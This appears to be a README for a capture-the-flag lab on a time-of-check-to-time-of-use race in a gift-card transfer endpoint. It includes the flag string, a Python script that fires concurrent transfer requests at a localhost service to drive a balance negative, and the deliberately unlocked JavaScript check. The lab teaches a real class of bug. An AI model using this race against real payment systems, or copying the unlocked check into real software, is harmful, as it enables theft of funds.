# Race Condition (TOCTOU) — Hard

**Category:** 08-business-logic
**Flag:** `FLAG{race_condition_hard_ok}` (returned once a transfer has driven a card's balance negative)

## Objective

`/api/redeem` is genuinely race-free now, whatever casing or
whitespace you throw at it. A newer transfer feature has its own
check-then-use, with no locking at all.

## Run

```bash
./run.sh   # port 16203
```

## Python

```python
import json, urllib.request, concurrent.futures

def fire(_):
    body = json.dumps({"fromCode": "GIFT100", "toCode": "EMPTY", "amount": 100}).encode()
    req = urllib.request.Request("http://localhost:16203/api/transfer", data=body,
                                  headers={"Content-Type": "application/json"}, method="POST")
    return urllib.request.urlopen(req).read().decode()

with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
    for r in ex.map(fire, range(5)):
        print(r)
```

## The Bug

```js
if (fromCard.balance < amount) return res.status(400)...;   // check
await delay(50);                                              // 🚨 no lock held
fromCard.balance -= amount;                                    // use
```

Fixing the vulnerable FUNCTION (the redeem lock) doesn't fix every
place money moves. The transfer endpoint was written independently,
for a different feature, and nobody carried the locking pattern over —
the exact same race, reintroduced in a new code path.
